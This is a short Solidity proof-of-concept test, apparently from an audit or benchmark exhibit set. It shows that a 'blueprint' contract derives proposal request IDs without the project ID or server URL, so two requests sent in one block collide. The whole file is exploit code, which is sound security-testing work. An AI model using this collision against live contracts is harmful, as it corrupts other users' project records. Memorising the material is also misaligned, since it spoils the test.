// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L10_r2 is ExhibitHarness {
    address private constant ATTACKER = address(0xB0B);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        bytes32 pid1 = bytes32(uint256(0x1111));
        bytes32 pid2 = bytes32(uint256(0x2222));
        string memory rec = "recParam";
        string memory url1 = "url1";
        string memory url2 = "url2";

        // Two proposal requests in the same block, different projects and serverURLs.
        // proposalRequest hashes (timestamp, user, base64RecParam, chainid) -- no projectId, no serverURL.
        vm.startPrank(ATTACKER);
        bytes32 req1 = blueprint.createProjectIDAndProposalRequest(pid1, rec, url1);
        bytes32 req2 = blueprint.createProjectIDAndProposalRequest(pid2, rec, url2);
        vm.stopPrank();

        assertEq(req1, req2, "request IDs did not collide");

        (, bytes32 prop1, ) = blueprint.getProjectInfo(pid1);
        (, bytes32 prop2, ) = blueprint.getProjectInfo(pid2);
        assertEq(prop1, prop2, "project proposal IDs differ");
    }
}
